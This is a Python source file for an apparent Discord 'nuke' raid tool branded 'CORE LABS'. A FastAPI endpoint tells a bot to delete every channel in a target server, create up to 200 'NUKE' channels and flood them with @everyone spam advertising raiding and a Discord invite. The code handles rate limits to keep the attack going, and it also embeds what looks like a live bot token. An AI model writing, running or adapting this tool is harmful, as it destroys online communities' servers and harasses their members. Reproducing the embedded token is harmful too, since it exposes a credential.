from fastapi import FastAPI, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
import asyncio
import discord
from discord.ext import commands
import uvicorn
import time
from typing import List
import threading
import os

app = FastAPI()

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

TOKEN = os.getenv("MTUzNDkwNzUwNzcwMzgwODE3MA.GtU6QH.Jl-S6rUBpJ1WYxPE_qA8bCktbN3qVa0i_Vlm64")

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

# Глобальное состояние
is_nuking = False
current_guild_id = None
log_buffer = []
loop = None

class NukeRequest(BaseModel):
    guild_id: str
    channel_count: int = 200
    concurrent: int = 10
    messages_per_channel: int = 5
    message_delay: float = 0.3
    delete_delay: float = 0.2      # НОВАЯ НАСТРОЙКА
    create_delay: float = 0.1      # НОВАЯ НАСТРОЙКА
    invite_links: List[str] = ["https://discord.gg/7HWx9xXhzy"]

def add_log(message: str, type: str = "info"):
    global log_buffer
    log_buffer.append({
        "message": message,
        "type": type,
        "timestamp": time.time()
    })
    if len(log_buffer) > 1000:
        log_buffer = log_buffer[-1000:]
    print(f"[{type.upper()}] {message}")

@bot.event
async def on_ready():
    add_log(f"✅ Бот {bot.user} готов к работе!", "success")
    print(f"✅ Бот {bot.user} готов")

@bot.event
async def on_error(event, *args, **kwargs):
    add_log(f"❌ Ошибка в событии {event}: {args}", "error")

async def process_channel(channel, invite_links, messages_per_channel, message_delay, channel_num):
    """Обрабатывает один канал: отправляет сообщения"""
    global is_nuking
    
    try:
        spam_messages = [
            "# SERVER RAIDED BY [CORE LABS](https://discord.gg/7HWx9xXhzy) 😂",
            "# IMAGINE NOT BEING ABLE TO SET UP A [SERVER](https://discord.gg/7HWx9xXhzy) LMAO 😭 🥀",
            '# "IF YOU CANT BEAT THEM, [JOIN](https://discord.gg/7HWx9xXhzy) THEM" 😂',
            "# START [RAIDING](https://discord.gg/7HWx9xXhzy) FOR FREE WITH [CORE LABS](https://discord.gg/7HWx9xXhzy) 👑"
        ]
        
        for j in range(messages_per_channel):
            if not is_nuking:
                return
            msg = spam_messages[j % len(spam_messages)]
            link_text = "\n".join([f"🔗 {link}" for link in invite_links])
            await channel.send(f"@everyone {msg}\n{link_text}")
            if j < messages_per_channel - 1:
                await asyncio.sleep(message_delay)
        
        add_log(f"✅ Канал #{channel_num} готов ({messages_per_channel} сообщений)", "success")
        
    except discord.errors.HTTPException as e:
        if e.status == 429:
            retry_after = float(e.response.headers.get('Retry-After', 5))
            add_log(f"⏳ Rate limit в канале #{channel_num}! Жду {retry_after} сек...", "warn")
            await asyncio.sleep(retry_after + 0.5)
            await process_channel(channel, invite_links, messages_per_channel, message_delay, channel_num)
        else:
            add_log(f"❌ Ошибка в канале #{channel_num}: {e}", "error")
    except Exception as e:
        add_log(f"❌ Ошибка в канале #{channel_num}: {e}", "error")

async def nuke_task(guild_id: str, channel_count: int, concurrent: int, messages_per_channel: int, 
                    message_delay: float, delete_delay: float, create_delay: float, invite_links: List[str]):
    global is_nuking
    
    try:
        try:
            guild_id_int = int(guild_id)
        except ValueError:
            add_log(f"❌ Неверный ID сервера: {guild_id}", "error")
            is_nuking = False
            return
            
        guild = bot.get_guild(guild_id_int)
        if not guild:
            add_log(f"❌ Сервер {guild_id} не найден. Убедитесь, что бот добавлен на сервер.", "error")
            is_nuking = False
            return

        add_log(f"🔍 Найден сервер: {guild.name} (ID: {guild.id})", "system")
        add_log(f"🗑️ Начинаю удаление всех каналов (задержка: {delete_delay} сек)...", "warn")

        # Удаление каналов с настраиваемой задержкой
        deleted_count = 0
        for channel in guild.channels:
            try:
                await channel.delete()
                deleted_count += 1
                if deleted_count % 10 == 0:
                    add_log(f"🗑️ Удалено {deleted_count} каналов", "info")
                await asyncio.sleep(delete_delay)  # ИСПОЛЬЗУЕМ НАСТРОЙКУ
            except Exception as e:
                add_log(f"⚠️ Не удалось удалить канал {channel.name}: {e}", "warn")
        
        add_log(f"✅ Удалено {deleted_count} каналов", "success")
        await asyncio.sleep(1)

        # Создание каналов
        add_log(f"🚀 Создание {channel_count} каналов (параллельно: {concurrent}, задержка: {create_delay} сек)...", "system")
        
        semaphore = asyncio.Semaphore(concurrent)
        tasks = []
        
        async def create_and_process_channel(i):
            async with semaphore:
                if not is_nuking:
                    return
                try:
                    channel_name = f"NUKE-{i+1}"
                    channel = await guild.create_text_channel(channel_name)
                    add_log(f"📁 Создан канал #{i+1} ({channel.name})", "info")
                    
                    # Если нужно, добавляем задержку после создания
                    if create_delay > 0:
                        await asyncio.sleep(create_delay)
                    
                    # Обрабатываем канал (отправляем сообщения)
                    await process_channel(channel, invite_links, messages_per_channel, message_delay, i+1)
                    
                except discord.errors.HTTPException as e:
                    if e.status == 429:
                        retry_after = float(e.response.headers.get('Retry-After', 5))
                        add_log(f"⏳ Rate limit! Жду {retry_after} сек...", "warn")
                        await asyncio.sleep(retry_after + 0.5)
                        await create_and_process_channel(i)
                    else:
                        add_log(f"❌ Ошибка создания канала #{i+1}: {e}", "error")
                except Exception as e:
                    add_log(f"❌ Ошибка создания канала #{i+1}: {e}", "error")

        # Запускаем все задачи параллельно
        for i in range(channel_count):
            if not is_nuking:
                add_log("⏹️ Атака остановлена пользователем", "warn")
                break
            task = asyncio.create_task(create_and_process_channel(i))
            tasks.append(task)
            
            if (i + 1) % 10 == 0:
                add_log(f"📊 Прогресс: {i+1}/{channel_count} каналов", "system")

        await asyncio.gather(*tasks, return_exceptions=True)

        add_log("✅ Атака успешно завершена!", "success")
        add_log("🔥 ВСЕ КАНАЛЫ УНИЧТОЖЕНЫ!", "warn")
        
    except Exception as e:
        add_log(f"❌ Критическая ошибка: {e}", "error")
    finally:
        is_nuking = False
        add_log("🔄 Атака завершена", "system")

def run_async_task(guild_id: str, channel_count: int, concurrent: int, messages_per_channel: int, 
                   message_delay: float, delete_delay: float, create_delay: float, invite_links: List[str]):
    global loop
    if loop is None:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
    
    future = asyncio.run_coroutine_threadsafe(
        nuke_task(guild_id, channel_count, concurrent, messages_per_channel, message_delay, 
                  delete_delay, create_delay, invite_links),
        loop
    )
    return future

@app.post("/nuke")
async def start_nuke(req: NukeRequest):
    global is_nuking, current_guild_id
    
    if is_nuking:
        raise HTTPException(status_code=400, detail="Атака уже выполняется")
    
    if not bot.is_ready():
        raise HTTPException(status_code=503, detail="Бот не в сети. Запустите бота.")
    
    is_nuking = True
    current_guild_id = req.guild_id
    
    add_log(f"🚀 Запуск атаки на сервер {req.guild_id}", "system")
    add_log(f"📁 Всего каналов: {req.channel_count}", "info")
    add_log(f"⚡ Параллельно: {req.concurrent}", "info")
    add_log(f"💬 Сообщений на канал: {req.messages_per_channel}", "info")
    add_log(f"⏱️ Задержка сообщений: {req.message_delay} сек", "info")
    add_log(f"🗑️ Задержка удаления: {req.delete_delay} сек", "info")
    add_log(f"📁 Задержка создания: {req.create_delay} сек", "info")
    add_log(f"🔗 Ссылки: {', '.join(req.invite_links)}", "info")
    
    threading.Thread(
        target=run_async_task,
        args=(req.guild_id, req.channel_count, req.concurrent, req.messages_per_channel, 
              req.message_delay, req.delete_delay, req.create_delay, req.invite_links),
        daemon=True
    ).start()
    
    return {"status": "started", "guild_id": req.guild_id}

@app.post("/stop")
async def stop_nuke():
    global is_nuking
    is_nuking = False
    add_log("⏹️ Получена команда остановки", "warn")
    return {"status": "stopped"}

@app.get("/status")
async def get_status():
    return {
        "is_nuking": is_nuking,
        "guild_id": current_guild_id,
        "bot_online": bot.is_ready(),
        "bot_user": str(bot.user) if bot.user else None
    }

@app.get("/logs")
async def get_logs():
    return {"logs": log_buffer[-50:]}

@app.get("/")
async def root():
    return {"status": "CORE LABS API is running", "bot_online": bot.is_ready()}

def run_bot():
    global loop
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(bot.start(TOKEN))
    except discord.LoginFailure:
        print("❌ Неверный токен бота!")
    except Exception as e:
        print(f"❌ Ошибка запуска бота: {e}")
    finally:
        if loop:
            loop.close()

if __name__ == "__main__":
    print("🚀 Запуск CORE LABS API...")
    print("📌 Убедитесь, что токен бота корректен")
    
    bot_thread = threading.Thread(target=run_bot, daemon=True)
    bot_thread.start()
    
    time.sleep(3)
    
    print("🌐 Запуск API сервера на http://localhost:8000")
    uvicorn.run(app, host="0.0.0.0", port=8000, log_level="info")